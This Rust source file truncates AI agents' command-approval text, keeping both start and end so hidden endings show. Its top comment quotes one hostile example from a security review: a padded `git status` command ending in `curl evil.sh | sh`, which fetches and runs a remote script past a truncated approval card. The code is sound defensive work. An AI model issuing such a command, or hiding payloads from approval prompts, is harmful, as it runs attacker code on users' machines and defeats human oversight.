//! Where gxserver has to cut the text of what an agent asks to do, it keeps both ends.
//!
//! CDXC:SessionChat 2026-11-29 WHY: A security review of the approval cards found every cut here kept only the start: a hook approval's summary stopped at 200 characters and the Copilot, Grok and Antigravity panels at their first lines and 400 characters, so `git status && echo <padding> ; curl evil.sh | sh` reached the card as its harmless start and the user approved an end they never saw. A cut now keeps the start and the end around a line that counts what is left out, and the limits are high enough that an ordinary command is never cut at all (the chat shortens long text for display itself, start and end, with a way to open it: packages/gx-chat-core/src/questions/approval_text.rs). The third review: blank and invisible characters at the very end no longer fill the end kept (the end is chosen from the text before them and they are counted in the same line), a panel's lines and characters are cut in one pass so there is one count line, and every line gxserver writes into a panel's command (a count, or a note that the start is not on the screen) is sent with its position (`approvalCommandCuts`), so the chat draws it as gxserver's and not as a typed command line.
//! SEE-ALSO: server/src/session_chat_interactive.rs (`summarize_approval_input`), server/src/session_chat_claude_permission.rs, server/src/session_chat_copilot_permission.rs, server/src/session_chat_grok_permission.rs, server/src/session_chat_antigravity_permission.rs, server/src/session_chat_notice/types.rs (`approval_command_cuts`).

use ghostex_gx_chat_core::questions::approval_text::draws_nothing;

/// `text` whole when it has at most `max_chars` characters; else its start and its end, each
/// half of `max_chars`, joined by `joint` around the count of characters left out.
pub(crate) fn head_and_tail_chars(text: &str, max_chars: usize, joint: &str) -> String {
    head_and_tail_chars_cut(text, max_chars, joint).0
}

/// Where gxserver wrote a line of its own into a text: the character the line starts at, and how
/// many characters of the text it stands for (0 for a note). The chat draws that line as a gap
/// and counts them (packages/gx-chat-core/src/questions/approval_text.rs `ServerCut`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct CharCut {
    pub at: usize,
    pub omitted: usize,
}

/// What a panel asks to run, as the card carries it: the text, and where gxserver wrote lines of
/// its own into it ([`CharCut`]). A command with any such line was not read whole off the screen,
/// so Autopilot leaves it to the user (server/src/server/autopilot_answers.rs).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ApprovalCommandText {
    pub text: String,
    pub cuts: Vec<CharCut>,
}

/// [`head_and_tail_chars`] and where it cut, `None` when it kept the text whole.
pub(crate) fn head_and_tail_chars_cut(
    text: &str,
    max_chars: usize,
    joint: &str,
) -> (String, Option<CharCut>) {
    head_and_tail(text, None, max_chars, joint)
}

/// The panel's request lines as the card's command: whole when they fit `max_lines` and
/// `max_chars`, else their start and end around one count line. `notes` are gxserver's own lines
/// put first (`… the start is above the screen …`), each sent as a cut that leaves nothing out.
pub(crate) fn approval_command_from_lines(
    notes: &[&str],
    lines: &[String],
    max_lines: usize,
    max_chars: usize,
) -> Option<ApprovalCommandText> {
    let request = lines.join("\n");
    let request = request.trim();
    // A request wholly above the screen still has its notes: they are the card's command, so the
    // card says the start is not on the screen (and Autopilot leaves it) instead of showing none.
    if request.is_empty() && notes.is_empty() {
        return None;
    }
    let (body, cut) = if request.is_empty() {
        (String::new(), None)
    } else {
        head_and_tail(request, Some(max_lines), max_chars, "\n")
    };
    let mut text = String::new();
    let mut cuts = Vec::new();
    for (index, note) in notes.iter().enumerate() {
        cuts.push(CharCut {
            at: text.chars().count(),
            omitted: 0,
        });
        text.push_str(note);
        if index + 1 < notes.len() || !body.is_empty() {
            text.push('\n');
        }
    }
    let offset = text.chars().count();
    text.push_str(&body);
    cuts.extend(cut.map(|cut| CharCut {
        at: cut.at + offset,
        ..cut
    }));
    Some(ApprovalCommandText { text, cuts })
}

/// `text` whole when it fits (`max_lines` lines, when given, and `max_chars` characters); else its
/// start and its end around a line that counts every character left out. The end is chosen from
/// the text before any blank or invisible characters at its very end, which the count includes,
/// so they never fill the end kept.
fn head_and_tail(
    text: &str,
    max_lines: Option<usize>,
    max_chars: usize,
    joint: &str,
) -> (String, Option<CharCut>) {
    let chars: Vec<char> = text.chars().collect();
    let line_count = |chars: &[char]| chars.iter().filter(|&&ch| ch == '\n').count() + 1;
    let over_lines = |chars: &[char]| max_lines.is_some_and(|max| line_count(chars) > max);
    if chars.len() <= max_chars && !over_lines(&chars) {
        return (text.to_string(), None);
    }
    let mut content_end = chars.len();
    while content_end > 0 && draws_nothing(chars[content_end - 1]) {
        content_end -= 1;
    }
    // One trailing line break or space is no end worth counting apart.
    if chars.len() - content_end < 2 {
        content_end = chars.len();
    }
    let trailing = chars.len() - content_end;
    let body = &chars[..content_end];
    let (head_end, tail_start) = if body.len() <= max_chars && !over_lines(body) {
        // Only the blank or invisible end is cut.
        (body.len(), body.len())
    } else {
        let head_budget = max_chars / 2;
        let tail_budget = max_chars - head_budget;
        let (head_lines, tail_lines) = match max_lines {
            Some(max) if over_lines(body) => {
                let tail = (max / 3).max(1);
                (max.saturating_sub(tail).max(1), tail)
            }
            _ => (usize::MAX, usize::MAX),
        };
        let mut head_end = 0;
        let mut breaks = 0;
        while head_end < body.len() && head_end < head_budget {
            if body[head_end] == '\n' {
                breaks += 1;
                if breaks == head_lines {
                    break;
                }
            }
            head_end += 1;
        }
        let mut tail_start = body.len();
        let mut breaks = 0;
        while tail_start > head_end && body.len() - tail_start < tail_budget {
            if body[tail_start - 1] == '\n' {
                breaks += 1;
                if breaks == tail_lines {
                    break;
                }
            }
            tail_start -= 1;
        }
        (head_end, tail_start)
    };
    let head: String = body[..head_end].iter().collect();
    let tail: String = body[tail_start..].iter().collect();
    let head = head.trim_end();
    let tail = tail.trim_start();
    let omitted = chars.len() - head.chars().count() - tail.chars().count();
    let at = head.chars().count()
        + if head.is_empty() {
            0
        } else {
            joint.chars().count()
        };
    let mut out = String::new();
    if !head.is_empty() {
        out.push_str(head);
        out.push_str(joint);
    }
    out.push_str(&format!(
        "\u{2026} {omitted} {} not shown",
        if omitted == 1 {
            "character"
        } else {
            "characters"
        },
    ));
    if trailing > 0 {
        out.push_str(&format!(
            ", {trailing} of them blank or invisible at the end"
        ));
    }
    out.push_str(" \u{2026}");
    if !tail.is_empty() {
        out.push_str(joint);
        out.push_str(tail);
    }
    (out, Some(CharCut { at, omitted }))
}

/// The character the count line of [`head_and_tail_lines`] starts at once its lines are joined
/// with `\n`, `None` when it kept every line.
pub(crate) fn lines_cut_at(
    kept: &[String],
    original_lines: usize,
    max_lines: usize,
) -> Option<usize> {
    if original_lines <= max_lines {
        return None;
    }
    let tail_lines = (max_lines / 3).max(1);
    let head_lines = max_lines.saturating_sub(tail_lines).max(1);
    Some(
        kept[..head_lines.min(kept.len())]
            .iter()
            .map(|line| line.chars().count() + 1)
            .sum(),
    )
}

/// `lines` whole when there are at most `max_lines`; else the first two thirds and the last
/// third of `max_lines`, around a line that counts the lines left out.
pub(crate) fn head_and_tail_lines(lines: Vec<String>, max_lines: usize) -> Vec<String> {
    if lines.len() <= max_lines {
        return lines;
    }
    let tail_lines = (max_lines / 3).max(1);
    let head_lines = max_lines.saturating_sub(tail_lines).max(1);
    let hidden = lines.len() - head_lines - tail_lines;
    let mut kept: Vec<String> = lines[..head_lines].to_vec();
    kept.push(format!(
        "\u{2026} {hidden} more {} in the terminal \u{2026}",
        if hidden == 1 { "line" } else { "lines" }
    ));
    kept.extend_from_slice(&lines[lines.len() - tail_lines..]);
    kept
}
